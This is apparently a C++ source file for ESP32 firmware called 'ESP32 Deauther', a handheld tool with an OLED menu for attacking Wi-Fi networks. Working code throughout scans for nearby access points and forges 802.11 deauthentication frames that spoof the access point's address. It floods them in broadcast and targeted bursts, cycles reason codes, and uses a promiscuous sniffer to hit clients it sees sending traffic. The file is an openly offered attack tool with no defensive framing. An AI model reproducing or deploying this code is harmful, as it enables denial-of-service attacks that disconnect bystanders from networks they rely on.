#include "deauther.h"
#include "utils.h"
#include "icons.h"
#include "menu.h"
#include "config.h"
#include "pins.h"
#include <U8g2lib.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_now.h>
#include <esp_timer.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <freertos/queue.h>

extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;

// =================================================
// CONFIGURATION
// =================================================
#define DEAUTHER_MAX_NETWORKS 30
#define DEAUTHER_MAX_STATIONS 50
#define MAX_PACKETS_PER_SECOND 500
#define DEAUTH_CHAN_RETRY_DELAY_MS 10
#define DEAUTH_BURST_COUNT 15
#define REASON_CYCLE_INTERVAL_MS 500

// =================================================
// COMPACT STRUCTURES
// =================================================
typedef struct __attribute__((packed)) {
    uint8_t bssid[6];
    uint8_t ssid[25];
    int16_t rssi;
    uint8_t channel;
    uint8_t encryption;
    bool selected;
} ap_record_t;

typedef struct __attribute__((packed)) {
    uint8_t station_mac[6];
    uint8_t ap_bssid[6];
    uint8_t channel;
    int16_t rssi;
} station_record_t;

typedef struct {
    uint8_t frame_control[2] = { 0xC0, 0x00 };
    uint8_t duration[2];
    uint8_t station[6];
    uint8_t sender[6];
    uint8_t access_point[6];
    uint8_t fragment_sequence[2] = { 0xF0, 0xFF };
    uint16_t reason;
} deauth_frame_t;

typedef struct {
    uint16_t frame_ctrl;
    uint16_t duration;
    uint8_t dest[6];
    uint8_t src[6];
    uint8_t bssid[6];
    uint16_t sequence_ctrl;
    uint8_t addr4[6];
} mac_hdr_t;

typedef struct {
    mac_hdr_t hdr;
    uint8_t payload[0];
} wifi_packet_t;

// =================================================
// GLOBALS - SCAN RESULTS
// =================================================
static ap_record_t scanned_aps[DEAUTHER_MAX_NETWORKS];
static station_record_t scanned_stations[DEAUTHER_MAX_STATIONS];
static int ap_count = 0;
static int station_count = 0;
static ap_record_t selected_ap;
static ap_record_t selected_aps[DEAUTHER_MAX_NETWORKS];
static int selected_ap_count = 0;
static station_record_t selected_station;
static bool station_selected = false;

// =================================================
// GLOBALS - ORIGINAL COMPATIBILITY
// =================================================
String deauthSSID[DEAUTHER_MAX_NETWORKS];
String deauthBSSID[DEAUTHER_MAX_NETWORKS];
int deauthChannels[DEAUTHER_MAX_NETWORKS];
int deauthRSSI[DEAUTHER_MAX_NETWORKS];
int deauthWifiCount = 0;
int deauthSelectedNetwork = 0;

deauth_frame_t deauth_frame;
int deauth_type = 0;
int deauth_eliminated = 0;
int deauth_curr_channel = 1;
bool deauth_active = false;
bool deauth_isScanning = false;
bool deauthExiting = false;
bool deauth_use_broadcast = false;
volatile bool deauth_processing = false;

// =================================================
// GLOBALS - UI STATE
// =================================================
enum DeauthScreen {
    DEAUTH_MAIN,
    DEAUTH_WIFI_LIST,
    DEAUTH_STATION_LIST,
    DEAUTH_DEAUTH,
    DEAUTH_STATUS,
    DEAUTH_SETTINGS,
    DEAUTH_MODE_SELECT,
    DEAUTH_REASON_SELECT
};

DeauthScreen deauth_currentScreen = DEAUTH_MAIN;
DeauthScreen deauth_lastScreen = DEAUTH_MAIN;
int deauth_cursor = 0;
int deauth_scrollTop = 0;
#define DEAUTH_VISIBLE_ITEMS 4

unsigned long lastButtonPressTime = 0;
const unsigned long DEBOUNCE_DELAY = 200;
unsigned long lastScreenUpdate = 0;
const unsigned long SCREEN_UPDATE_INTERVAL = 50;

// =================================================
// GLOBALS - ATTACK STATE
// =================================================
enum AttackMode {
    ATTACK_MODE_NORMAL,
    ATTACK_MODE_BROADCAST,
    ATTACK_MODE_FLOOD
};
AttackMode currentAttackMode = ATTACK_MODE_NORMAL;

static TaskHandle_t deauth_task_handle = NULL;
static volatile bool deauth_task_running = false;
static volatile bool deauth_stop_requested = false;
static uint32_t deauth_packets_sent = 0;

// =================================================
// GLOBALS - REASON CODES
// =================================================
static const uint16_t reasonCodes[50] = {
    0, 1, 2, 3, 4, 5, 6, 7, 8, 9,
    10, 11, 12, 13, 14, 15, 16, 17, 18, 19,
    20, 21, 22, 23, 24, 25, 26, 27, 28, 29,
    30, 31, 32, 33, 34, 35, 36, 37, 38, 39,
    40, 41, 42, 43, 44, 45, 46, 47, 48, 49
};

static const char* const reasonShortDesc[50] = {
    "Reserved", "Unspec", "AuthInv", "Leaving", "Inactive",
    "APBusy", "Class2", "Class3", "Leaving", "NotAuth",
    "Power", "ChanChg", "BSS Trn", "InvElem", "MIC Fail",
    "4WayTO", "GrpKeyTO", "ElemDiff", "InvGrpCiph", "InvPairCiph",
    "InvAKMP", "UnsupRSNE", "InvRSNECap", "802.1X Fail", "CiphRej",
    "TDLS", "TDLS", "TDLS", "TDLS", "TDLS",
    "QoS", "QoS NoBW", "QoS Many", "QoS Range", "QoS TCLAS",
    "QoS TCLAS", "QoS Fail", "QoS Fail", "QoS Fail", "QoS Fail",
    "R40", "R41", "R42", "R43", "R44", "R45", "R46", "R47", "R48", "R49"
};

static int currentReasonIdx = 0;
static bool autoCycleRunning = false;
static unsigned long lastReasonChange = 0;
static const unsigned long REASON_CYCLE_INTERVAL = 500;

// =================================================
// FORWARD DECLARATIONS
// =================================================
static void drawDeauthMenu(const char* title, const char* items[], int count);
static void drawDeauthInfo(const char* title, const char* line1,
                           const char* line2, const char* line3,
                           const char* line4);
void goDeauthScreen(DeauthScreen s);
void backDeauthScreen();
void scanDeauthNetworks();
void startDeauth(int wifi_number, int attack_type, uint16_t reason);
void stopDeauth();
void deauthSniffer(void *buf, wifi_promiscuous_pkt_type_t type);
void sendDeauthPacket(const uint8_t* targetMac, const uint8_t* apMac, uint16_t reason);
void sendBroadcastDeauth(const uint8_t* apMac, uint16_t reason);
bool isDebouncedPress(int pin);
void showDeauthPopup(const char* message, int duration = 800);
void screenAttackMode();
void screenReasonSelect();
void screenDeauthTarget();
void screenDeauthSettings();
void screenDeauthMain();
void screenDeauthStatus();
void screenDeauthWifiList();

// =================================================
// MENU-FONT STYLE UI HELPERS
// =================================================

static void uiDrawRoundedBox(int x, int y, int w, int h, int r) {
    if (w < 2 * r) r = w / 2;
    if (h < 2 * r) r = h / 2;

    u8g2.drawHLine(x + r, y, w - 2 * r);
    u8g2.drawHLine(x + r, y + h - 1, w - 2 * r);
    u8g2.drawVLine(x, y + r, h - 2 * r);
    u8g2.drawVLine(x + w - 1, y + r, h - 2 * r);

    u8g2.drawCircle(x + r, y + r, r, U8G2_DRAW_UPPER_LEFT);
    u8g2.drawCircle(x + w - r - 1, y + r, r, U8G2_DRAW_UPPER_RIGHT);
    u8g2.drawCircle(x + r, y + h - r - 1, r, U8G2_DRAW_LOWER_LEFT);
    u8g2.drawCircle(x + w - r - 1, y + h - r - 1, r, U8G2_DRAW_LOWER_RIGHT);
}

static void uiDrawFilledRoundedBox(int x, int y, int w, int h, int r) {
    if (w < 2 * r) r = w / 2;
    if (h < 2 * r) r = h / 2;

    u8g2.drawBox(x + r, y, w - 2 * r, h);
    u8g2.drawBox(x, y + r, w, h - 2 * r);

    u8g2.drawDisc(x + r, y + r, r, U8G2_DRAW_ALL);
    u8g2.drawDisc(x + w - r - 1, y + r, r, U8G2_DRAW_ALL);
    u8g2.drawDisc(x + r, y + h - r - 1, r, U8G2_DRAW_ALL);
    u8g2.drawDisc(x + w - r - 1, y + h - r - 1, r, U8G2_DRAW_ALL);
}

// =================================================
// UNIFIED MENU DRAWING
// =================================================
static void drawDeauthMenu(const char* title, const char* items[], int count) {
    u8g2.clearBuffer();

    const int offsetY      = 4;
    const int boxX         = 4;
    const int boxY         = 22;
    const int boxW         = 120;
    const int boxH         = 36;
    const int cornerR      = 8;
    const int visibleItems = 4;
    const int itemHeight   = 9;

    // ---------- STATUS BAR (top left) ----------
    u8g2.setFont(u8g2_font_5x8_tr);
    u8g2.setCursor(2, offsetY + 8);
    if (deauth_active) {
        u8g2.print("● RUN");
    } else {
        u8g2.print("○ IDLE");
    }

    // ---------- TITLE (centered) ----------
    u8g2.setFont(u8g2_font_6x13_tr);
    int titleWidth = u8g2.getStrWidth(title);
    int titleX = (128 - titleWidth) / 2;
    u8g2.setCursor(titleX, offsetY + 14);
    u8g2.print(title);

    // ---------- ROUNDED BOX ----------
    uiDrawRoundedBox(boxX, boxY, boxW, boxH, cornerR);

    if (count <= 0) {
        u8g2.setFont(u8g2_font_6x10_tr);
        u8g2.setCursor(boxX + 16, boxY + 24);
        u8g2.print("No items");
        u8g2.sendBuffer();
        return;
    }

    // ---------- SCROLL ----------
    if (deauth_cursor < 0) deauth_cursor = 0;
    if (deauth_cursor >= count) deauth_cursor = count - 1;

    if (count > visibleItems) {
        deauth_scrollTop = deauth_cursor - 1;
        if (deauth_scrollTop < 0) deauth_scrollTop = 0;
        if (deauth_scrollTop + visibleItems > count)
            deauth_scrollTop = count - visibleItems;
    } else {
        deauth_scrollTop = 0;
    }

    int startItem = deauth_scrollTop;
    int endItem   = startItem + visibleItems;
    if (endItem > count) endItem = count;

    int totalItems  = endItem - startItem;
    int totalHeight = totalItems * itemHeight;
    int startY      = boxY + (boxH - totalHeight) / 2 + 7;

    // ---------- ITEMS ----------
    for (int i = startItem; i < endItem; i++) {
        int posInList = i - startItem;
        int yPos      = startY + posInList * itemHeight;
        int textWidth = u8g2.getStrWidth(items[i]);
        int textX     = boxX + (boxW - textWidth) / 2;

        if (i == deauth_cursor) {
            int itemBoxX = boxX + 4;
            int itemBoxW = boxW - 8;
            int itemBoxY = yPos - 7;
            int itemBoxH = 9;

            uiDrawFilledRoundedBox(itemBoxX, itemBoxY, itemBoxW, itemBoxH, 4);

            u8g2.setDrawColor(0);
            u8g2.setFont(u8g2_font_6x10_tr);
            u8g2.setCursor(textX, yPos);
            u8g2.print(items[i]);
            u8g2.setDrawColor(1);
        } else {
            u8g2.setFont(u8g2_font_6x10_tr);
            u8g2.setCursor(textX, yPos);
            u8g2.print(items[i]);
        }
    }

    // ---------- SCROLL INDICATORS ----------
    if (deauth_scrollTop > 0) {
        u8g2.setFont(u8g2_font_6x10_tr);
        u8g2.setCursor(boxX + 54, boxY + 4);
        u8g2.print("^");
    }
    if (deauth_scrollTop + visibleItems < count) {
        u8g2.setFont(u8g2_font_6x10_tr);
        u8g2.setCursor(boxX + 54, boxY + boxH - 4);
        u8g2.print("v");
    }

    u8g2.sendBuffer();
}

// =================================================
// INFO SCREEN
// =================================================
static void drawDeauthInfo(const char* title, const char* line1,
                           const char* line2, const char* line3,
                           const char* line4) {
    u8g2.clearBuffer();

    const int offsetY = 4;
    const int boxX    = 4;
    const int boxY    = 22;
    const int boxW    = 120;
    const int boxH    = 36;
    const int cornerR = 8;

    u8g2.setFont(u8g2_font_5x8_tr);
    u8g2.setCursor(2, offsetY + 8);
    u8g2.print(deauth_active ? "● RUN" : "○ IDLE");

    u8g2.setFont(u8g2_font_6x13_tr);
    int titleWidth = u8g2.getStrWidth(title);
    int titleX = (128 - titleWidth) / 2;
    u8g2.setCursor(titleX, offsetY + 14);
    u8g2.print(title);

    uiDrawRoundedBox(boxX, boxY, boxW, boxH, cornerR);

    u8g2.setFont(u8g2_font_6x10_tr);
    int y = boxY + 12;
    if (line1 && line1[0]) { u8g2.setCursor(boxX + 8, y); u8g2.print(line1); y += 8; }
    if (line2 && line2[0]) { u8g2.setCursor(boxX + 8, y); u8g2.print(line2); y += 8; }
    if (line3 && line3[0]) { u8g2.setCursor(boxX + 8, y); u8g2.print(line3); y += 8; }
    if (line4 && line4[0]) { u8g2.setCursor(boxX + 8, y); u8g2.print(line4); y += 8; }

    u8g2.sendBuffer();
}

// =================================================
// DEAUTH PACKET TEMPLATE
// =================================================
static const uint8_t deauth_packet_template[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00
};

// =================================================
// CHANNEL MANAGEMENT
// =================================================
static esp_err_t deauth_set_channel_robust(int channel) {
    if (channel < 1 || channel > 13) return ESP_ERR_INVALID_ARG;

    uint8_t cur_ch = 0;
    wifi_second_chan_t cur_sec = WIFI_SECOND_CHAN_NONE;

    if (esp_wifi_get_channel(&cur_ch, &cur_sec) == ESP_OK && cur_ch == (uint8_t)channel) {
        return ESP_OK;
    }

    esp_err_t err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (err == ESP_OK) return ESP_OK;

    delay(DEAUTH_CHAN_RETRY_DELAY_MS);
    return esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
}

// =================================================
// SEND DEAUTH PACKETS
// =================================================
void sendBroadcastDeauth(const uint8_t* apMac, uint16_t reason) {
    uint8_t deauth[26];
    memcpy(deauth, deauth_packet_template, sizeof(deauth_packet_template));

    uint8_t broadcast_mac[] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    memcpy(&deauth[4], broadcast_mac, 6);
    memcpy(&deauth[10], apMac, 6);
    memcpy(&deauth[16], apMac, 6);

    uint16_t seq = (esp_random() & 0xFFF) << 4;
    deauth[22] = seq & 0xFF;
    deauth[23] = (seq >> 8) & 0xFF;
    deauth[24] = reason & 0xFF;
    deauth[25] = (reason >> 8) & 0xFF;

    esp_wifi_80211_tx(WIFI_IF_STA, deauth, sizeof(deauth), false);
    deauth_packets_sent++;
}

void sendDeauthPacket(const uint8_t* targetMac, const uint8_t* apMac, uint16_t reason) {
    uint8_t deauth[26];
    memcpy(deauth, deauth_packet_template, sizeof(deauth_packet_template));

    memcpy(&deauth[4], targetMac, 6);
    memcpy(&deauth[10], apMac, 6);
    memcpy(&deauth[16], apMac, 6);

    uint16_t seq = (esp_random() & 0xFFF) << 4;
    deauth[22] = seq & 0xFF;
    deauth[23] = (seq >> 8) & 0xFF;
    deauth[24] = reason & 0xFF;
    deauth[25] = (reason >> 8) & 0xFF;

    esp_wifi_80211_tx(WIFI_IF_STA, deauth, sizeof(deauth), false);
    deauth_packets_sent++;
}

// =================================================
// SNIFFER CALLBACK
// =================================================
void IRAM_ATTR deauthSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (deauth_processing || !deauth_active) return;
    deauth_processing = true;

    const wifi_promiscuous_pkt_t *raw_packet = (wifi_promiscuous_pkt_t *)buf;
    const wifi_packet_t *packet = (wifi_packet_t *)raw_packet->payload;
    const mac_hdr_t *mac_header = &packet->hdr;

    uint16_t packet_type = mac_header->frame_ctrl & 0x000C;

    if (packet_type == 0x0008 && deauth_active) {
        uint16_t currentReason = reasonCodes[currentReasonIdx];

        if (autoCycleRunning) {
            unsigned long now = millis();
            if (now - lastReasonChange > REASON_CYCLE_INTERVAL) {
                currentReasonIdx = (currentReasonIdx + 1) % 50;
                lastReasonChange = now;
                currentReason = reasonCodes[currentReasonIdx];
            }
        }

        for (int i = 0; i < ap_count; i++) {
            if (memcmp(mac_header->bssid, scanned_aps[i].bssid, 6) == 0) {
                if (deauth_type == 0 || deauth_type == 1) {
                    sendDeauthPacket(mac_header->src, mac_header->bssid, currentReason);
                    deauth_eliminated += 2;
                }
                if (deauth_type == 2) {
                    for (int j = 0; j < 3; j++) {
                        sendBroadcastDeauth(mac_header->bssid, currentReason);
                        deauth_eliminated++;
                    }
                }
                break;
            }
        }
    }

    deauth_processing = false;
}

// =================================================
// DEAUTH TASK
// =================================================
static void deauth_task(void *param) {
    deauth_task_running = true;
    deauth_stop_requested = false;

    uint32_t last_log = 0;

    while (!deauth_stop_requested) {
        uint16_t currentReason = reasonCodes[currentReasonIdx];

        if (autoCycleRunning) {
            unsigned long now = millis();
            if (now - lastReasonChange > REASON_CYCLE_INTERVAL) {
                currentReasonIdx = (currentReasonIdx + 1) % 50;
                lastReasonChange = now;
                currentReason = reasonCodes[currentReasonIdx];
            }
        }

        if (selected_ap_count > 0) {
            for (int sel_idx = 0; sel_idx < selected_ap_count; sel_idx++) {
                if (deauth_stop_requested) break;

                int channel = selected_aps[sel_idx].channel;
                deauth_set_channel_robust(channel);

                for (int burst = 0; burst < DEAUTH_BURST_COUNT; burst++) {
                    if (deauth_stop_requested) break;
                    sendBroadcastDeauth(selected_aps[sel_idx].bssid, currentReason);
                    deauth_eliminated++;
                }

                for (int i = 0; i < station_count; i++) {
                    if (deauth_stop_requested) break;
                    if (memcmp(scanned_stations[i].ap_bssid, selected_aps[sel_idx].bssid, 6) == 0) {
                        for (int burst = 0; burst < DEAUTH_BURST_COUNT; burst++) {
                            if (deauth_stop_requested) break;
                            sendDeauthPacket(scanned_stations[i].station_mac,
                                            selected_aps[sel_idx].bssid, currentReason);
                            deauth_eliminated += 2;
                        }
                    }
                }
                delay(5);
            }
        } else if (selected_ap.bssid[0] != 0) {
            int channel = selected_ap.channel;
            if (channel < 1 || channel > 13) channel = 6;
            deauth_set_channel_robust(channel);

            for (int burst = 0; burst < DEAUTH_BURST_COUNT; burst++) {
                if (deauth_stop_requested) break;
                sendBroadcastDeauth(selected_ap.bssid, currentReason);
                deauth_eliminated++;
            }

            for (int i = 0; i < station_count; i++) {
                if (deauth_stop_requested) break;
                if (memcmp(scanned_stations[i].ap_bssid, selected_ap.bssid, 6) == 0) {
                    for (int burst = 0; burst < DEAUTH_BURST_COUNT; burst++) {
                        if (deauth_stop_requested) break;
                        sendDeauthPacket(scanned_stations[i].station_mac,
                                        selected_ap.bssid, currentReason);
                        deauth_eliminated += 2;
                    }
                }
            }
        }

        uint32_t now = millis();
        if (now - last_log >= 5000) {
            Serial.printf("Deauth: %u pkts/sec, %u eliminated\n",
                         deauth_packets_sent / 5, deauth_eliminated);
            deauth_packets_sent = 0;
            last_log = now;
        }

        delay(10);
    }

    deauth_task_running = false;
    deauth_stop_requested = false;
    deauth_task_handle = NULL;
    vTaskDelete(NULL);
}

// =================================================
// POPUP
// =================================================
void showDeauthPopup(const char* message, int duration) {
    showPopupMessage("Deauther", message);
    delay(duration);
}

// =================================================
// DEAUTH CONTROL
// =================================================
void startDeauth(int wifi_number, int attack_type, uint16_t reason) {
    if (deauth_task_running) {
        showPopupMessage("Already Running!", "Stop first");
        delay(800);
        return;
    }

    deauth_eliminated = 0;
    deauth_packets_sent = 0;
    deauth_type = attack_type;
    deauth_frame.reason = reason;

    if (wifi_number < ap_count) {
        selected_ap = scanned_aps[wifi_number];
        selected_ap_count = 1;
        selected_aps[0] = selected_ap;
    }

    WiFi.softAPdisconnect();
    WiFi.mode(WIFI_MODE_STA);

    esp_wifi_stop();
    delay(50);
    esp_wifi_start();
    delay(50);

    BaseType_t rc = xTaskCreate(deauth_task, "deauth_task", 4096, NULL, 5, &deauth_task_handle);
    if (rc != pdPASS) {
        showPopupMessage("Task create fail!", "", "");
        delay(800);
        return;
    }

    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(deauthSniffer);

    deauth_active = true;

    char targetStr[30];
    if (wifi_number < ap_count) {
        snprintf(targetStr, sizeof(targetStr), "Target: %s", deauthSSID[wifi_number].c_str());
    } else {
        snprintf(targetStr, sizeof(targetStr), "Target: All");
    }
    char modeStr[20];
    snprintf(modeStr, sizeof(modeStr), "Mode: %s",
             attack_type == 0 ? "Normal" : attack_type == 1 ? "Broadcast" : "Flood");
    showPopupMessage("Deauth Started!", targetStr, modeStr);
    delay(1000);
    goDeauthScreen(DEAUTH_STATUS);
}

void stopDeauth() {
    if (!deauth_active) {
        showPopupMessage("Not Running!", "Nothing to stop");
        delay(800);
        return;
    }

    deauth_stop_requested = true;

    int wait_count = 0;
    while (deauth_task_handle != NULL && wait_count < 100) {
        delay(10);
        wait_count++;
    }

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);

    deauth_active = false;
    deauth_task_running = false;
    deauth_stop_requested = false;
    deauth_task_handle = NULL;
    deauth_type = 0;
    autoCycleRunning = false;

    showPopupMessage("Deauth Stopped", "Attack ended");
    delay(1000);
}

// =================================================
// SCAN FUNCTIONS
// =================================================
void scanDeauthNetworks() {
    deauth_isScanning = true;

    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(30, "Scanning...");
    CenteredStr(45, "Looking for networks");
    u8g2.sendBuffer();

    WiFi.scanDelete();
    int n = WiFi.scanNetworks();

    ap_count = 0;
    for (int i = 0; i < n && i < DEAUTHER_MAX_NETWORKS; i++) {
        wifi_auth_mode_t enc = WiFi.encryptionType(i);
        if (enc == WIFI_AUTH_OPEN || enc == WIFI_AUTH_WEP) continue;

        scanned_aps[ap_count].channel = WiFi.channel(i);
        scanned_aps[ap_count].rssi = WiFi.RSSI(i);
        scanned_aps[ap_count].encryption = enc;
        scanned_aps[ap_count].selected = false;

        uint8_t* bssid = WiFi.BSSID(i);
        memcpy(scanned_aps[ap_count].bssid, bssid, 6);

        String ssid = WiFi.SSID(i);
        if (ssid.length() == 0) ssid = "Hidden";
        strncpy((char*)scanned_aps[ap_count].ssid, ssid.c_str(), 24);
        scanned_aps[ap_count].ssid[24] = '\0';

        deauthSSID[ap_count] = ssid;
        deauthBSSID[ap_count] = WiFi.BSSIDstr(i);
        deauthChannels[ap_count] = scanned_aps[ap_count].channel;
        deauthRSSI[ap_count] = scanned_aps[ap_count].rssi;

        ap_count++;
    }
    deauthWifiCount = ap_count;
    deauthSelectedNetwork = 0;

    station_count = 0;
    esp_wifi_set_promiscuous(true);
    delay(1500);
    esp_wifi_set_promiscuous(false);

    deauth_isScanning = false;
}

// =================================================
// BUTTON DEBOUNCE
// =================================================
bool isDebouncedPress(int pin) {
    if (millis() - lastButtonPressTime < DEBOUNCE_DELAY) return false;
    if (digitalRead(pin) == LOW) {
        lastButtonPressTime = millis();
        return true;
    }
    return false;
}

// =================================================
// NAVIGATION
// =================================================
void goDeauthScreen(DeauthScreen s) {
    deauth_lastScreen = deauth_currentScreen;
    deauth_currentScreen = s;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
    lastScreenUpdate = 0;
    u8g2.clearBuffer();
    u8g2.sendBuffer();
    delay(50);
}

void backDeauthScreen() {
    deauth_currentScreen = deauth_lastScreen;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
    lastScreenUpdate = 0;
    u8g2.clearBuffer();
    u8g2.sendBuffer();
    delay(50);
}

// =================================================
// SCREEN: Reason Code Select
// =================================================
void screenReasonSelect() {
    const char* items[] = {
        "Auto-Cycle All",
        "Stop Auto-Cycle",
        "Manual Select",
        "Back"
    };
    int count = 4;

    drawDeauthMenu("Reason Codes", items, count);

    u8g2.setFont(u8g2_font_5x8_tr);
    u8g2.setCursor(2, 62);
    u8g2.print("R:");
    u8g2.print(reasonCodes[currentReasonIdx]);
    u8g2.print(" ");
    u8g2.print(reasonShortDesc[currentReasonIdx]);
    if (autoCycleRunning) {
        u8g2.setCursor(96, 62);
        u8g2.print("CYCLE");
    }
    u8g2.sendBuffer();

    if (isDebouncedPress(BTN_UP)) {
        deauth_cursor = (deauth_cursor - 1 + count) % count;
    }
    if (isDebouncedPress(BTN_DOWN)) {
        deauth_cursor = (deauth_cursor + 1) % count;
    }
    if (isDebouncedPress(BTN_SELECT)) {
        switch(deauth_cursor) {
            case 0:
                autoCycleRunning = true;
                lastReasonChange = millis();
                showPopupMessage("Auto-Cycle ON", "", "");
                delay(500);
                break;
            case 1:
                autoCycleRunning = false;
                showPopupMessage("Auto-Cycle OFF", "", "");
                delay(500);
                break;
            case 2: {
                currentReasonIdx = (currentReasonIdx + 1) % 50;
                char msg[30];
                sprintf(msg, "Reason: %d", reasonCodes[currentReasonIdx]);
                showPopupMessage(msg, "", "");
                delay(400);
                break;
            }
            case 3:
                goDeauthScreen(DEAUTH_MODE_SELECT);
                break;
        }
    }
    if (isDebouncedPress(BTN_BACK)) {
        goDeauthScreen(DEAUTH_MODE_SELECT);
    }
}

// =================================================
// SCREEN: Attack Mode
// =================================================
void screenAttackMode() {
    const char* items[] = {
        "Normal Mode",
        "Broadcast Mode",
        "Flood Mode",
        "Reason Codes",
        "Back"
    };
    int count = 5;

    drawDeauthMenu("Attack Mode", items, count);

    u8g2.setFont(u8g2_font_5x8_tr);
    u8g2.setCursor(2, 62);
    u8g2.print("M:");
    switch(currentAttackMode) {
        case ATTACK_MODE_NORMAL: u8g2.print("Norm"); break;
        case ATTACK_MODE_BROADCAST: u8g2.print("Brdc"); break;
        case ATTACK_MODE_FLOOD: u8g2.print("Fld"); break;
    }
    u8g2.print(" R:");
    u8g2.print(reasonCodes[currentReasonIdx]);
    if (autoCycleRunning) {
        u8g2.setCursor(100, 62);
        u8g2.print("CYC");
    }
    u8g2.sendBuffer();

    if (isDebouncedPress(BTN_UP)) {
        deauth_cursor = (deauth_cursor - 1 + count) % count;
    }
    if (isDebouncedPress(BTN_DOWN)) {
        deauth_cursor = (deauth_cursor + 1) % count;
    }
    if (isDebouncedPress(BTN_SELECT)) {
        switch(deauth_cursor) {
            case 0:
                currentAttackMode = ATTACK_MODE_NORMAL;
                deauth_type = 0;
                showPopupMessage("Normal Mode", "", "");
                delay(400);
                break;
            case 1:
                currentAttackMode = ATTACK_MODE_BROADCAST;
                deauth_type = 1;
                showPopupMessage("Broadcast Mode", "", "");
                delay(400);
                break;
            case 2:
                currentAttackMode = ATTACK_MODE_FLOOD;
                deauth_type = 2;
                showPopupMessage("Flood Mode", "", "");
                delay(400);
                break;
            case 3:
                goDeauthScreen(DEAUTH_REASON_SELECT);
                break;
            case 4:
                goDeauthScreen(DEAUTH_DEAUTH);
                break;
        }
    }
    if (isDebouncedPress(BTN_BACK)) {
        goDeauthScreen(DEAUTH_DEAUTH);
    }
}

// =================================================
// SCREEN: Deauth Target
// =================================================
void screenDeauthTarget() {
    if (deauthSelectedNetwork >= ap_count) {
        goDeauthScreen(DEAUTH_WIFI_LIST);
        return;
    }

    const char* items[] = {"Start Attack", "Attack Mode", "Back"};
    int count = 3;

    drawDeauthMenu("Attack Target", items, count);

    u8g2.setFont(u8g2_font_5x8_tr);
    String target = deauthSSID[deauthSelectedNetwork];
    if (target.length() > 10) target = target.substring(0, 8) + "..";
    u8g2.setCursor(2, 62);
    u8g2.print("T:");
    u8g2.print(target.c_str());
    u8g2.setCursor(80, 62);
    u8g2.print("CH");
    u8g2.print(deauthChannels[deauthSelectedNetwork]);
    u8g2.setCursor(104, 62);
    u8g2.print(deauthRSSI[deauthSelectedNetwork]);
    u8g2.sendBuffer();

    if (isDebouncedPress(BTN_UP)) {
        deauth_cursor = (deauth_cursor - 1 + count) % count;
    }
    if (isDebouncedPress(BTN_DOWN)) {
        deauth_cursor = (deauth_cursor + 1) % count;
    }
    if (isDebouncedPress(BTN_SELECT)) {
        if (deauth_cursor == 0) {
            int attackType = 0;
            switch(currentAttackMode) {
                case ATTACK_MODE_NORMAL: attackType = 0; break;
                case ATTACK_MODE_BROADCAST: attackType = 1; break;
                case ATTACK_MODE_FLOOD: attackType = 2; break;
                default: attackType = 0;
            }
            startDeauth(deauthSelectedNetwork, attackType, reasonCodes[currentReasonIdx]);
        } else if (deauth_cursor == 1) {
            goDeauthScreen(DEAUTH_MODE_SELECT);
        } else if (deauth_cursor == 2) {
            goDeauthScreen(DEAUTH_MAIN);
        }
    }
    if (isDebouncedPress(BTN_BACK)) {
        goDeauthScreen(DEAUTH_MAIN);
    }
}

// =================================================
// SCREEN: Settings
// =================================================
void screenDeauthSettings() {
    const char* items[] = {
        "SSID: " DEAUTHER_AP_SSID,
        "Pass: " DEAUTHER_AP_PASS,
        "Frames: Burst 15",
        "Rate Limit: 500/s",
        "Back"
    };
    int count = 5;

    drawDeauthMenu("Settings", items, count);

    if (isDebouncedPress(BTN_UP)) {
        deauth_cursor = (deauth_cursor - 1 + count) % count;
    }
    if (isDebouncedPress(BTN_DOWN)) {
        deauth_cursor = (deauth_cursor + 1) % count;
    }
    if (isDebouncedPress(BTN_SELECT)) {
        if (deauth_cursor == count - 1) {
            backDeauthScreen();
        } else {
            showPopupMessage("Read-only", "", "");
            delay(800);
        }
    }
    if (isDebouncedPress(BTN_BACK)) {
        backDeauthScreen();
    }
}

// =================================================
// SCREEN: Main
// =================================================
void screenDeauthMain() {
    const char* items[] = {
        "Scan WiFi",
        "Select Target",
        "Start Attack",
        "Stop Attack",
        "Attack Mode",
        "Status",
        "Settings",
        "Back"
    };
    int count = 8;

    drawDeauthMenu("ESP32 Deauther", items, count);

    if (isDebouncedPress(BTN_UP)) {
        deauth_cursor = (deauth_cursor - 1 + count) % count;
        lastScreenUpdate = 0;
    }
    if (isDebouncedPress(BTN_DOWN)) {
        deauth_cursor = (deauth_cursor + 1) % count;
        lastScreenUpdate = 0;
    }
    if (isDebouncedPress(BTN_SELECT)) {
        if (deauth_cursor == 0) {
            scanDeauthNetworks();
        }
        else if (deauth_cursor == 1) {
            if (ap_count > 0) {
                goDeauthScreen(DEAUTH_WIFI_LIST);
            } else {
                showPopupMessage("Scan first!", "", "");
                delay(1000);
            }
        }
        else if (deauth_cursor == 2) {
            if (ap_count > 0 && deauthSelectedNetwork < ap_count) {
                goDeauthScreen(DEAUTH_DEAUTH);
            } else {
                showPopupMessage("Select target!", "", "");
                delay(1000);
            }
        }
        else if (deauth_cursor == 3) {
            if (deauth_active) {
                stopDeauth();
            } else {
                showPopupMessage("Not running!", "", "");
                delay(800);
            }
        }
        else if (deauth_cursor == 4) {
            goDeauthScreen(DEAUTH_MODE_SELECT);
        }
        else if (deauth_cursor == 5) {
            goDeauthScreen(DEAUTH_STATUS);
        }
        else if (deauth_cursor == 6) {
            goDeauthScreen(DEAUTH_SETTINGS);
        }
        else if (deauth_cursor == 7) {
            deauthExiting = true;
        }
    }
    if (isDebouncedPress(BTN_BACK)) {
        deauthExiting = true;
    }
}

// =================================================
